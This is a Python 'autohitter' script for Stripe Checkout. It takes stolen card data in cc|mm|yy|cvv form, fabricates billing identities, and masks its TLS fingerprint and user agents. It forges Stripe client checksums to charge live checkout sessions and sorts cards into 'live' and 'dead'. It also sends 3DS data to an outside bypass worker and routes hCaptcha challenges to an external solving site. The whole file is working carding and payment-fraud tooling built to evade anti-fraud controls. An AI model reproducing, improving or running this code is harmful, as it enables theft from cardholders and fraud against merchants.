"""
Stripe Checkout autohitter — ported from cli.php
Synchronous (requests-based); wrap calls in asyncio.to_thread() from the bot.
"""

import base64
import hashlib
import json
import random
import re
import ssl
import time
import uuid
from urllib.parse import unquote

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.ssl_ import create_urllib3_context

# ── TLS Fingerprint Masking ───────────────────────────────────────────────────

_CHROME_CIPHERS = (
    "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:"
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
    "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305"
)


class _TLSAdapter(HTTPAdapter):
    def _make_ctx(self):
        ctx = create_urllib3_context(ssl_version=ssl.PROTOCOL_TLS_CLIENT)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_ciphers(_CHROME_CIPHERS)
        return ctx

    def init_poolmanager(self, *args, **kwargs):
        kwargs["ssl_context"] = self._make_ctx()
        return super().init_poolmanager(*args, **kwargs)

    def proxy_manager_for(self, proxy, **proxy_kwargs):
        proxy_kwargs["ssl_context"] = self._make_ctx()
        return super().proxy_manager_for(proxy, **proxy_kwargs)


# ── Helpers ──────────────────────────────────────────────────────────────────

_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0",
]


def _ua():
    return random.choice(_UAS)


def _rand_hex(length):
    return "".join(random.choices("abcdef0123456789", k=length))


def _uuidv4():
    return str(uuid.uuid4())


def proxy_device_id(proxy, salt):
    if not proxy:
        return _uuidv4()
    h = hashlib.md5((proxy + salt).encode()).hexdigest()
    return "{}-{}-4{}-{}{}-{}".format(
        h[0:8], h[8:12], h[13:16],
        format((int(h[16], 16) & 0x3) | 0x8, "x"), h[17:20],
        h[20:32],
    )


def xor_encode(text):
    return "".join(chr(ord(c) ^ 5) for c in text)


def js_checksum(pm_id):
    raw = '{"id":"' + pm_id + '"'
    encoded = base64.b64encode(xor_encode(raw).encode("latin-1")).decode()
    encoded = encoded.replace("/", "%2F").replace("+", "%2B")
    return encoded + "eCUl"


def parse_card(s):
    parts = re.split(r"[|:]", s.strip())
    if len(parts) != 4:
        return None
    cc = parts[0].strip()
    mm = parts[1].strip().zfill(2)
    yy = parts[2].strip()
    if len(yy) <= 2:
        yy = "20" + yy
    cvv = parts[3].strip()
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


# ── BIN Lookup ───────────────────────────────────────────────────────────────

def _extract_bin_country_code(d):
    for k in ("country_code", "countryCode", "CountryCode", "iso_code2", "ISO", "iso"):
        val = d.get(k)
        if not val or not isinstance(val, str):
            continue
        c = re.sub(r"[^A-Za-z]", "", val).upper()
        if len(c) == 2:
            return c
    country = d.get("country")
    if isinstance(country, str) and len(country) == 2:
        c = country.upper()
        if re.match(r"^[A-Z]{2}$", c):
            return c
    nested = d.get("Country")
    if isinstance(nested, dict):
        a2 = nested.get("A2")
        if isinstance(a2, str):
            c = re.sub(r"[^A-Za-z]", "", a2).upper()
            if len(c) == 2:
                return c
    return ""


def _issuer_country_override(bank, country_name, api_code):
    api_code = re.sub(r"[^A-Za-z]", "", str(api_code)).upper()
    api_code = api_code if len(api_code) == 2 else ""
    blob = (str(bank) + " " + str(country_name)).lower()
    if re.search(r"\bwielkopolsk|\bpolsk[iy]?\s+bank|\bs\.\s*p\.\s*z\s*o\.?\s*o\.?\b|pko\s*bp|bank\s*pekao|millennium|santander\s*bank\s*polska|ing\s*\(?pol|getin\s*noble", blob, re.I):
        return "PL"
    if re.search(r"\bhdfc\b|\bicici\b|\baxis\b|\bstate\s+bank\b|\bsbi\b|\bbank\s*of\s*india\b|\bpunjab\s+national\b", blob, re.I):
        return "IN"
    return api_code


def bin_lookup(bin6):
    try:
        r = requests.get(f"https://bins.antipublic.cc/bins/{bin6}", timeout=10)
        d = r.json() if r.status_code == 200 else {}
    except Exception:
        d = {}

    if d.get("brand"):
        ccode = _extract_bin_country_code(d)
        ccode = _issuer_country_override(d.get("bank", ""), d.get("country_name", ""), ccode)
        return {
            "brand": d.get("brand", "UNKNOWN").upper(),
            "type": d.get("type", "UNKNOWN").upper(),
            "level": d.get("level", "STANDARD").upper(),
            "bank": d.get("bank", "Unknown"),
            "country": d.get("country_name", "Unknown"),
            "country_code": ccode,
        }

    try:
        r = requests.get(f"https://data.handyapi.com/bin/{bin6}", timeout=10)
        d = r.json() if r.status_code == 200 else {}
    except Exception:
        d = {}

    ccode = _extract_bin_country_code(d)
    nested = d.get("Country", {})
    if not ccode and isinstance(nested, dict):
        a2 = nested.get("A2", "")
        ccode = re.sub(r"[^A-Za-z]", "", str(a2)).upper()[:2]
    ccode = _issuer_country_override(d.get("Issuer", ""), nested.get("Name", "") if isinstance(nested, dict) else "", ccode)

    return {
        "brand": d.get("Scheme", "UNKNOWN").upper(),
        "type": d.get("Type", "UNKNOWN").upper(),
        "level": d.get("CardTier", "STANDARD").upper(),
        "bank": d.get("Issuer", "Unknown"),
        "country": nested.get("Name", "Unknown") if isinstance(nested, dict) else "Unknown",
        "country_code": ccode if len(ccode) == 2 else "",
    }


# ── Billing / Identity Generation ────────────────────────────────────────────

_BILLING_ADDRESSES = {
    "US": [
        ("3501 S Main St", "Gainesville", "FL", "32601"),
        ("3501 Main St", "Frederica", "DE", "19946"),
        ("311 Otter Way", "Frederica", "DE", "19946"),
        ("5035 93rd Ave", "Pinellas Park", "FL", "33782"),
        ("635 Orange Ct", "Rockledge", "FL", "32955"),
        ("190 SW 3rd Ct", "Florida City", "FL", "33034"),
    ],
    "GB": [
        ("221B Baker Street", "London", "", "NW1 6XE"),
        ("10 Downing Street", "London", "", "SW1A 2AA"),
        ("1 Princes Street", "Edinburgh", "", "EH2 2EQ"),
        ("30 St Mary Axe", "London", "", "EC3A 8BF"),
    ],
    "CA": [
        ("100 Queen St W", "Toronto", "ON", "M5H 2N2"),
        ("123 Main St", "Vancouver", "BC", "V6B 1A1"),
        ("745 Rue de la Gauchetiere O", "Montreal", "QC", "H5A 1E3"),
        ("88 Wellington St", "Ottawa", "ON", "K1A 0A9"),
    ],
    "DE": [
        ("Marienplatz 8", "Munich", "BY", "80331"),
        ("Unter den Linden 77", "Berlin", "BE", "10117"),
        ("Neuer Wall 72", "Hamburg", "HH", "20354"),
    ],
    "FR": [
        ("52 Rue de Rivoli", "Paris", "IDF", "75004"),
        ("12 Cours Mirabeau", "Aix-en-Provence", "PAC", "13100"),
        ("40 La Canebiere", "Marseille", "PAC", "13001"),
    ],
    "AU": [
        ("1 Macquarie St", "Sydney", "NSW", "2000"),
        ("200 Collins St", "Melbourne", "VIC", "3000"),
        ("Queen St Mall", "Brisbane", "QLD", "4000"),
    ],
    "JP": [
        ("1-1 Marunouchi", "Chiyoda", "TY", "100-0005"),
        ("2-8-1 Nishishinjuku", "Shinjuku", "TY", "163-8001"),
    ],
    "IT": [
        ("Piazza del Colosseo 1", "Roma", "RM", "00184"),
        ("Via Monte Napoleone 8", "Milano", "MI", "20121"),
    ],
    "ES": [
        ("Calle de Alcala 42", "Madrid", "M", "28014"),
        ("Passeig de Gracia 43", "Barcelona", "B", "08007"),
    ],
    "NL": [
        ("Damrak 1", "Amsterdam", "NH", "1012 LG"),
        ("Coolsingel 40", "Rotterdam", "ZH", "3011 AD"),
    ],
    "IE": [
        ("O'Connell Street Upper", "Dublin", "D", "D01 F5P8"),
        ("St Patrick's St", "Cork", "M", "T12 YX76"),
    ],
    "IN": [
        ("12 MG Road", "Bengaluru", "KA", "560001"),
        ("145 Nehru Place", "New Delhi", "DL", "110019"),
        ("Nariman Point", "Mumbai", "MH", "400021"),
        ("Salt Lake Sector V", "Kolkata", "WB", "700091"),
    ],
    "PL": [
        ("ul. Marszalkowska 104/122", "Warszawa", "", "00-006"),
        ("ul. Piotrkowska 270", "Lodz", "", "90-361"),
        ("ul. Florianska 41", "Krakow", "", "31-019"),
    ],
    "BE": [
        ("Rue Neuve 123", "Brussels", "", "1000"),
        ("Meir 50", "Antwerp", "", "2000"),
        ("Veldstraat 82", "Ghent", "", "9000"),
    ],
}

_EMAIL_DOMAINS = {
    "US": ["gmail.com", "yahoo.com", "outlook.com", "icloud.com"],
    "CA": ["gmail.com", "yahoo.ca", "outlook.com", "hotmail.com"],
    "GB": ["outlook.com", "yahoo.co.uk", "hotmail.co.uk", "icloud.com"],
    "DE": ["gmx.de", "web.de", "t-online.de", "outlook.com"],
    "FR": ["laposte.net", "orange.fr", "free.fr", "outlook.com"],
    "AU": ["gmail.com", "outlook.com", "yahoo.com.au", "icloud.com"],
    "JP": ["gmail.com", "yahoo.co.jp", "outlook.com", "icloud.com"],
    "IT": ["libero.it", "virgilio.it", "outlook.com", "gmail.com"],
    "ES": ["gmail.com", "yahoo.es", "outlook.com", "hotmail.com"],
    "NL": ["gmail.com", "outlook.com", "ziggo.nl", "hotmail.com"],
    "IE": ["gmail.com", "outlook.com", "yahoo.com", "icloud.com"],
    "IN": ["gmail.com", "yahoo.co.in", "outlook.com", "rediffmail.com"],
    "PL": ["gmail.com", "wp.pl", "o2.pl", "outlook.com"],
    "BE": ["gmail.com", "hotmail.com", "outlook.com", "skynet.be"],
}

_BROWSER_LANGS = {
    "GB": "en-GB", "DE": "de-DE", "FR": "fr-FR", "JP": "ja-JP",
    "ES": "es-ES", "IT": "it-IT", "NL": "nl-NL", "AU": "en-AU",
    "CA": "en-CA", "IE": "en-IE", "IN": "en-IN", "PL": "pl-PL", "BE": "nl-BE",
}

_BROWSER_TZ = {
    "US": "-300", "CA": "-300", "GB": "0", "IE": "0",
    "FR": "-60", "DE": "-60", "NL": "-60", "ES": "-60", "IT": "-60",
    "AU": "-660", "JP": "-540", "IN": "-330", "PL": "-60", "BE": "-60",
}


def _pick_billing(iso2):
    iso2 = re.sub(r"[^A-Z]", "", (iso2 or "US").upper())
    if len(iso2) != 2:
        iso2 = "US"
    addrs = _BILLING_ADDRESSES.get(iso2, _BILLING_ADDRESSES["US"])
    country = iso2 if iso2 in _BILLING_ADDRESSES else "US"
    return random.choice(addrs), country


def _email_domain(iso2):
    domains = _EMAIL_DOMAINS.get(iso2, ["gmail.com", "outlook.com", "yahoo.com", "icloud.com"])
    return random.choice(domains)


def _phone_e164(iso2):
    iso2 = re.sub(r"[^A-Z]", "", (iso2 or "US").upper())
    if iso2 in ("US", "CA"):
        return "+1" + str(random.randint(2000000000, 9999999999))
    if iso2 == "GB":
        return "+447" + str(random.randint(100000000, 999999999))
    if iso2 == "DE":
        return "+4915" + str(random.randint(100000000, 999999999))
    if iso2 == "FR":
        return "+336" + str(random.randint(10000000, 99999999))
    if iso2 == "AU":
        return "+614" + str(random.randint(10000000, 99999999))
    if iso2 == "IN":
        return "+91" + str(random.randint(6000000000, 9999999999))
    if iso2 == "PL":
        return "+48" + str(random.randint(500000000, 799999999))
    if iso2 == "BE":
        return "+32" + str(random.randint(460000000, 499999999))
    return "+1" + str(random.randint(2000000000, 9999999999))


# ── Response Classification ──────────────────────────────────────────────────

LIVE_PATTERNS = {
    "insufficient_funds": "Insufficient Funds",
    "card has insufficient funds": "Insufficient Funds",
    "INSUFFICIENT_FUNDS": "Insufficient Funds",
    "incorrect_cvc": "Incorrect CVC",
    "security code is incorrect": "Incorrect CVC",
    "INVALID SECURITY CODE": "Incorrect CVC",
}

DEAD_PATTERNS = {
    "generic_decline": "Generic Decline",
    "card_declined": "Card Declined",
    "your card was declined": "Card Declined",
    "card_decline_rate_limit_exceeded": "Rate Limited",
    "do_not_honor": "Do Not Honor",
    "fraudulent": "Fraudulent",
    "stolen_card": "Stolen Card",
    "lost_card": "Lost Card",
    "pickup_card": "Pickup Card",
    "expired_card": "Expired Card",
    "Your card has expired": "Expired Card",
    "incorrect_number": "Incorrect Number",
    "Your card number is incorrect": "Incorrect Number",
    "invalid_cvc": "Invalid CVC",
    "invalid_account": "Invalid Account",
    "Invalid account": "Invalid Account",
    "invalid_expiry_month": "Invalid Expiry Month",
    "invalid_expiry_year": "Invalid Expiry Year",
    "expiration year is invalid": "Invalid Expiry Year",
    "expiration month is invalid": "Invalid Expiry Month",
    "card is not supported": "Card Not Supported",
    "processing_error": "Processing Error",
    "intent_confirmation_challenge": "Confirmation Challenge",
    "setup_intent_authentication_failure": "Auth Failure",
    "failed authentication": "Auth Failure",
    "challenge_required": "3DS Challenge Required",
    "authentication_challenge": "OTP Required",
    "verification_url": "HCAPTCHA Required",
    "testmode_charges_only": "Testmode Only",
    "api_key_expired": "API Key Expired",
    "status of canceled": "Session Voided",
    "ProxyError": "Proxy Error",
    "computed invoice amount does not match": "Invoice amount mismatch",
    "transaction_not_allowed": "Transaction Not Allowed",
    "restricted_card": "Restricted Card",
    "not_permitted": "Not Permitted",
    "currency_not_supported": "Currency Not Supported",
    "try_again_later": "Try Again Later",
    "call_issuer": "Call Issuer",
    "merchant_blacklist": "Merchant Blacklist",
    "security_violation": "Security Violation",
    "service_not_allowed": "Service Not Allowed",
    "approve_with_id": "Approve With ID",
    "issuer_not_available": "Issuer Not Available",
    "withdrawal_count_limit_exceeded": "Withdrawal Limit",
    "reenter_transaction": "Reenter Transaction",
    "no_action_taken": "No Action Taken",
    "revocation_of_all_authorizations": "Revocation",
    "live_mode_test_card": "Test Card",
    "refer_to_issuer": "Refer To Issuer",
}


def _classify(raw):
    if not raw:
        return {"status": "dead", "msg": "Empty response"}
    for pat, label in LIVE_PATTERNS.items():
        if pat.lower() in raw.lower():
            return {"status": "live", "msg": label}
    for pat, label in DEAD_PATTERNS.items():
        if pat.lower() in raw.lower():
            return {"status": "dead", "msg": label}
    return None


def _extract_error(j):
    if isinstance(j, dict):
        err = j.get("error", {})
        if isinstance(err, dict):
            msg = err.get("message")
            if msg:
                return msg
        pi = j.get("payment_intent", {})
        if isinstance(pi, dict):
            lpe = pi.get("last_payment_error", {})
            if isinstance(lpe, dict):
                if lpe.get("message"):
                    return lpe["message"]
                if lpe.get("decline_code"):
                    return lpe["decline_code"]
                if lpe.get("code"):
                    return lpe["code"]
        lpe2 = j.get("last_payment_error", {})
        if isinstance(lpe2, dict):
            if lpe2.get("message"):
                return lpe2["message"]
            if lpe2.get("decline_code"):
                return lpe2["decline_code"]
            if lpe2.get("code"):
                return lpe2["code"]
        if isinstance(err, dict):
            return err.get("decline_code") or err.get("code") or "Payment Failed"
    return "Payment Failed"


# ── Session Builder ──────────────────────────────────────────────────────────

def _build_session(proxy=None):
    s = requests.Session()
    s.mount("https://", _TLSAdapter())
    s.verify = False
    s.headers.update({"User-Agent": _ua()})
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def _stripe_headers(ua_str):
    return {
        "Accept": "application/json",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://checkout.stripe.com",
        "Referer": "https://checkout.stripe.com/",
        "User-Agent": ua_str,
    }


# ── Amount Extraction ────────────────────────────────────────────────────────

def _amount_from_init(init):
    if init.get("expected_amount") is not None:
        try:
            return int(init["expected_amount"])
        except (ValueError, TypeError):
            pass

    inv = init.get("invoice")
    if isinstance(inv, dict):
        if "amount_due" in inv:
            return int(inv["amount_due"] or 0)
        if "amount_remaining" in inv:
            return int(inv["amount_remaining"] or 0)
        if inv.get("total"):
            return int(inv["total"])
        lines = inv.get("lines", {}).get("data", [])
        total = sum(int(ln.get("amount", 0)) for ln in lines if isinstance(ln, dict))
        if total > 0:
            return total

    lig = init.get("line_item_group")
    if isinstance(lig, dict):
        if lig.get("total"):
            return int(lig["total"])
        items = lig.get("line_items", [])
        if items and isinstance(items[0], dict) and items[0].get("total"):
            return int(items[0]["total"])

    if init.get("total") is not None:
        try:
            return int(init["total"])
        except (ValueError, TypeError):
            pass

    return 0


def _init_is_success(j):
    if "error" in j:
        return False
    return "currency" in j or "line_item_group" in j or "invoice" in j or "account_settings" in j


# ── grab_session ─────────────────────────────────────────────────────────────

def grab_session(checkout_url, proxy=None):
    m = re.search(r"(cs_live_[a-zA-Z0-9]+)", checkout_url)
    if not m:
        return {"error": "Could not extract cs_live from URL"}
    cs = m.group(1)

    pk = ""
    if "#" in checkout_url:
        hash_raw = checkout_url.split("#", 1)[1]
        try:
            hash_decoded = unquote(hash_raw)
            b64 = base64.b64decode(hash_decoded)
            xored = "".join(chr(b ^ 5) for b in b64)
            pk_data = json.loads(xored)
            if isinstance(pk_data, dict) and pk_data.get("apiKey"):
                pk = pk_data["apiKey"]
        except Exception:
            pass

    sess = _build_session(proxy)
    ua_str = sess.headers["User-Agent"]

    if not pk:
        try:
            page = sess.get(checkout_url, timeout=30).text
            pm = re.search(r"pk_live_[a-zA-Z0-9]+", page)
            if pm:
                pk = pm.group(0)
            else:
                return {"error": "Could not extract pk_live"}
        except Exception as e:
            return {"error": f"Request failed: {e}"}

    headers = _stripe_headers(ua_str)
    try:
        r = sess.post(
            f"https://api.stripe.com/v1/payment_pages/{cs}/init",
            data={"key": pk, "eid": "NA", "browser_locale": "en-US", "redirect_type": "stripe_js"},
            headers=headers,
            timeout=30,
        )
        init = r.json()
    except Exception as e:
        return {"error": f"Init request failed: {e}"}

    if not isinstance(init, dict):
        return {"error": "Session init failed (invalid JSON)"}

    if "error" in init:
        em = init["error"]
        msg = em.get("message", json.dumps(em)) if isinstance(em, dict) else str(em)
        return {"error": msg}

    if not _init_is_success(init):
        return {"error": init.get("message", "Session init failed (unrecognized payload)")}

    amount = _amount_from_init(init)

    product = "Unknown"
    try:
        product = init["invoice"]["lines"]["data"][0]["price"]["product"]["name"]
    except (KeyError, IndexError, TypeError):
        try:
            product = init["line_item_group"]["line_items"][0]["name"]
        except (KeyError, IndexError, TypeError):
            try:
                product = init["product"]["name"]
            except (KeyError, TypeError):
                pass

    email = init.get("customer_email") or ""
    if not email:
        cust = init.get("customer")
        if isinstance(cust, dict):
            email = cust.get("email", "")

    return {
        "pk": pk,
        "cs": cs,
        "amount": amount,
        "currency": (init.get("currency") or "USD").upper(),
        "merchant": (init.get("account_settings") or {}).get("display_name", "Unknown"),
        "product": product,
        "email": email,
        "success_url": init.get("success_url", ""),
        "init": init,
    }


# ── charge ───────────────────────────────────────────────────────────────────

def charge(cc, mm, yy, cvv, pk, cs, init, proxy=None, bin_country_code="US"):
    sess = _build_session(proxy)
    ua_str = sess.headers["User-Agent"]
    headers = _stripe_headers(ua_str)

    fnames = ["John", "Jane", "Alex", "Chris", "Sam", "Taylor", "Jordan", "Logan"]
    lnames = ["Smith", "Doe", "Brown", "Miller", "Wilson", "Davis", "Moore", "Taylor"]
    fname = random.choice(fnames)
    lname = random.choice(lnames)

    bin_country_code = re.sub(r"[^A-Z]", "", (bin_country_code or "US").upper())
    if len(bin_country_code) != 2:
        bin_country_code = "US"

    checkout_currency = (init.get("currency") or "").upper()
    billing_iso = "IN" if checkout_currency == "INR" else bin_country_code
    addr, billing_country = _pick_billing(billing_iso)
    phone = _phone_e164(billing_country)
    domain = _email_domain(billing_country)
    email = f"{fname.lower()}.{lname.lower()}{random.randint(1000, 9999)}@{domain}"

    if init.get("customer_email"):
        email = init["customer_email"]

    checksum = init.get("init_checksum", "")

    guid = proxy_device_id(proxy, "guid")
    muid = proxy_device_id(proxy, "muid")
    sid = proxy_device_id(proxy, "sid")

    pm_data = {
        "type": "card",
        "card[number]": cc,
        "card[cvc]": cvv,
        "card[exp_month]": mm,
        "card[exp_year]": yy,
        "billing_details[name]": f"{fname} {lname}",
        "billing_details[email]": email,
        "billing_details[phone]": phone,
        "billing_details[address][country]": billing_country,
        "billing_details[address][line1]": addr[0],
        "billing_details[address][city]": addr[1],
        "billing_details[address][state]": addr[2],
        "billing_details[address][postal_code]": addr[3],
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": pk,
    }

    time.sleep(random.uniform(0.3, 1.5))

    try:
        r = sess.post("https://api.stripe.com/v1/payment_methods", data=pm_data, headers=headers, timeout=30)
        raw_pm = r.text
        pm = r.json()
    except Exception as e:
        return {"status": "dead", "msg": f"PM request failed: {e}"}

    if "id" not in (pm or {}) and "integration surface is unsupported" in ((pm or {}).get("error", {}).get("message", "") if isinstance(pm, dict) else "").lower():
        tag = _rand_hex(10)
        pm_data["payment_user_agent"] = f"stripe.js/{tag}; stripe-js-v3/{tag}; checkout"
        try:
            r = sess.post("https://api.stripe.com/v1/payment_methods", data=pm_data, headers=headers, timeout=30)
            raw_pm = r.text
            pm = r.json()
        except Exception as e:
            return {"status": "dead", "msg": f"PM request failed: {e}"}

    if not pm or "id" not in pm:
        msg = (pm.get("error", {}) or {}).get("message", "PM creation failed") if isinstance(pm, dict) else "PM creation failed"
        res = _classify(raw_pm)
        return res if res else {"status": "dead", "msg": msg}

    pm_id = pm["id"]
    pm_enc = js_checksum(pm_id + _rand_hex(4))

    time.sleep(random.randint(2, 5))

    # Re-fetch init for fresh checksum (Stripe drift)
    try:
        ref_r = sess.post(
            f"https://api.stripe.com/v1/payment_pages/{cs}/init",
            data={"key": pk, "eid": "NA", "browser_locale": "en-US", "redirect_type": "stripe_js"},
            headers=headers,
            timeout=30,
        )
        ref = ref_r.json()
        if isinstance(ref, dict) and not ref.get("error") and ref.get("init_checksum"):
            init = ref
            checksum = ref["init_checksum"]
    except Exception:
        pass

    amount = _amount_from_init(init)

    confirm_data = {
        "eid": "NA",
        "payment_method": pm_id,
        "consent[terms_of_service]": "accepted",
        "expected_amount": str(amount),
        "expected_payment_method_type": "card",
        "key": pk,
        "version": _rand_hex(10),
        "init_checksum": checksum,
        "js_checksum": pm_enc,
        "guid": guid,
        "muid": muid,
        "sid": sid,
    }

    try:
        r = sess.post(f"https://api.stripe.com/v1/payment_pages/{cs}/confirm", data=confirm_data, headers=headers, timeout=30)
        raw_confirm = r.text
        cj = r.json()
    except Exception as e:
        return {"status": "dead", "msg": f"Confirm request failed: {e}"}

    if cj.get("status") == "succeeded":
        return {"status": "charge", "msg": "Payment Successful"}

    pi_data = cj.get("payment_intent") or {}
    next_action = {}
    if isinstance(pi_data, dict):
        na = pi_data.get("next_action") or {}
        if isinstance(na, dict):
            next_action = na.get("use_stripe_sdk") or {}
    action_type = next_action.get("type", "") if isinstance(next_action, dict) else ""

    # hCaptcha / intent_confirmation_challenge
    if action_type == "intent_confirmation_challenge":
        stripe_js = next_action.get("stripe_js") or {}
        verify_url = stripe_js.get("verification_url", "") if isinstance(stripe_js, dict) else ""
        rqdata = stripe_js.get("rqdata", "") if isinstance(stripe_js, dict) else ""

        if verify_url and rqdata:
            pi_secret = pi_data.get("client_secret", "")
            try:
                vr = sess.post(
                    f"https://api.stripe.com{verify_url}",
                    data={"key": pk, "client_secret": pi_secret},
                    headers=headers,
                    timeout=30,
                )
                vj = vr.json()
            except Exception:
                return {"status": "dead", "msg": "hCaptcha verify request failed"}

            vstatus = vj.get("status", "")
            if vstatus == "succeeded":
                return {"status": "charge", "msg": "Payment Successful"}
            if vstatus == "requires_payment_method":
                lpe = vj.get("last_payment_error") or {}
                msg = lpe.get("message") or lpe.get("decline_code") or "Declined"
                res = _classify(msg if isinstance(msg, str) else json.dumps(vj))
                return res if res else {"status": "dead", "msg": msg}
            if vstatus == "requires_action":
                v_na = vj.get("next_action") or {}
                v_sdk = (v_na.get("use_stripe_sdk") or {}) if isinstance(v_na, dict) else {}
                v_3ds_source = v_sdk.get("three_d_secure_2_source") if isinstance(v_sdk, dict) else None
                v_server_tid = v_sdk.get("server_transaction_id") if isinstance(v_sdk, dict) else None

                if v_3ds_source:
                    return {
                        "status": "3ds",
                        "msg": "3DS Detected",
                        "3ds_data": {
                            "source": v_3ds_source,
                            "server_tid": v_server_tid,
                            "pk": pk,
                            "pi_id": vj.get("id") or pi_data.get("id", ""),
                            "secret": vj.get("client_secret") or pi_secret,
                            "ua_str": ua_str,
                            "browser_lang": _BROWSER_LANGS.get(billing_country, "en-US"),
                            "browser_tz": _BROWSER_TZ.get(billing_country, "-300"),
                        },
                    }

                return {
                    "status": "hcaptcha",
                    "msg": "hCaptcha Required",
                    "hcaptcha": True,
                    "hcaptcha_data": {
                        "pk": pk,
                        "pi_id": pi_data.get("id", ""),
                        "pi_secret": pi_secret,
                        "verify_url": verify_url,
                        "rqdata": rqdata,
                    },
                }
            return {"status": "dead", "msg": f"PI status: {vstatus}"}

        return {
            "status": "hcaptcha",
            "msg": "hCaptcha Required",
            "hcaptcha": True,
            "hcaptcha_data": {
                "pk": pk,
                "pi_id": pi_data.get("id", ""),
                "pi_secret": pi_data.get("client_secret", ""),
                "verify_url": "",
                "rqdata": "",
            },
        }

    # No next_action — hard decline
    if not pi_data.get("next_action"):
        res = _classify(raw_confirm)
        if res:
            return res
        msg = _extract_error(cj)
        if msg != "Payment Failed":
            return {"status": "dead", "msg": msg}

    # 3DS — return data for caller to handle bypass with progress message
    source = None
    server_tid = None
    secret = None
    pi_id = None
    if isinstance(pi_data, dict):
        na = pi_data.get("next_action") or {}
        sdk = (na.get("use_stripe_sdk") or {}) if isinstance(na, dict) else {}
        if isinstance(sdk, dict):
            source = sdk.get("three_d_secure_2_source")
            server_tid = sdk.get("server_transaction_id")
        secret = pi_data.get("client_secret")
        pi_id = pi_data.get("id")

    if not source:
        if (pi_data.get("status") or "") == "succeeded":
            return {"status": "charge", "msg": "Payment Successful (No 3DS)"}
        res = _classify(raw_confirm)
        return res if res else {"status": "dead", "msg": _extract_error(cj)}

    return {
        "status": "3ds",
        "msg": "3DS Detected",
        "3ds_data": {
            "source": source,
            "server_tid": server_tid,
            "pk": pk,
            "pi_id": pi_id,
            "secret": secret,
            "ua_str": ua_str,
            "browser_lang": _BROWSER_LANGS.get(billing_country, "en-US"),
            "browser_tz": _BROWSER_TZ.get(billing_country, "-300"),
        },
    }


# ── 3DS Bypass ───────────────────────────────────────────────────────────────

TDS_BYPASS_URL = "https://tds2-worker.dotjsx.workers.dev"


def bypass_3ds_co(data):
    source = data["source"]
    server_tid = data["server_tid"]
    pk = data["pk"]
    pi_id = data["pi_id"]
    secret = data["secret"]
    ua_str = data["ua_str"]

    tds_data = {
        "source": source,
        "browser": json.dumps({
            "fingerprintAttempted": True,
            "fingerprintData": base64.b64encode(json.dumps({"threeDSServerTransID": server_tid}).encode()).decode(),
            "challengeWindowSize": None,
            "threeDSCompInd": "Y",
            "browserJavaEnabled": False,
            "browserJavascriptEnabled": True,
            "browserLanguage": data.get("browser_lang", "en-US"),
            "browserColorDepth": "24",
            "browserScreenHeight": "1080",
            "browserScreenWidth": "1920",
            "browserTZ": data.get("browser_tz", "-300"),
            "browserUserAgent": ua_str,
        }),
        "one_click_authn_device_support[hosted]": "false",
        "one_click_authn_device_support[same_origin_frame]": "false",
        "one_click_authn_device_support[spc_eligible]": "true",
        "one_click_authn_device_support[webauthn_eligible]": "true",
        "one_click_authn_device_support[publickey_credentials_get_allowed]": "true",
        "key": pk,
    }

    tds_headers = {
        "Accept": "application/json",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://js.stripe.com",
        "Referer": "https://js.stripe.com/",
        "User-Agent": ua_str,
    }

    try:
        tr = requests.post(TDS_BYPASS_URL, data=tds_data, headers=tds_headers, timeout=30)
        tds = tr.json()
    except Exception:
        return {"status": "dead", "msg": "Payment failed"}

    # Final PI status check
    try:
        fr = requests.get(
            f"https://api.stripe.com/v1/payment_intents/{pi_id}",
            params={"key": pk, "is_stripe_sdk": "false", "client_secret": secret},
            headers=tds_headers,
            timeout=30,
        )
        raw_final = fr.text
        final = fr.json()
    except Exception:
        return {"status": "dead", "msg": "Payment failed"}

    if final.get("status") == "succeeded":
        return {"status": "charge", "msg": "Payment Successful"}

    res = _classify(raw_final)
    if res and res["status"] == "live":
        return res

    return {"status": "dead", "msg": "Payment failed"}


# ── hCaptcha helpers ──────────────────────────────────────────────────────────

def poll_pi_status(pk, pi_id, pi_secret):
    url = f"https://api.stripe.com/v1/payment_intents/{pi_id}?key={pk}&client_secret={pi_secret}"
    try:
        r = requests.get(url, headers={"Accept": "application/json"}, timeout=15)
        j = r.json()
    except Exception:
        return {"status": "unknown", "msg": "Invalid response"}
    st = j.get("status") or "unknown"
    if st == "succeeded":
        return {"status": "charge", "msg": "Payment Successful"}
    if st == "requires_payment_method":
        lpe = j.get("last_payment_error") or {}
        msg = lpe.get("message") or lpe.get("decline_code") or "Declined"
        return {"status": "dead", "msg": str(msg)}
    if st == "requires_action":
        return {"status": "waiting", "msg": "Waiting for captcha"}
    if st == "processing":
        return {"status": "processing", "msg": "Processing"}
    return {"status": st, "msg": f"PI status: {st}"}


def make_solve_url(checkout_url, hcaptcha_data=None):
    payload = {}
    if hcaptcha_data:
        payload.update(hcaptcha_data)
    payload.setdefault("checkout_url", checkout_url)
    token = base64.b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode()
    return f"https://captcha-site-kohl.vercel.app/solve?d={token}"
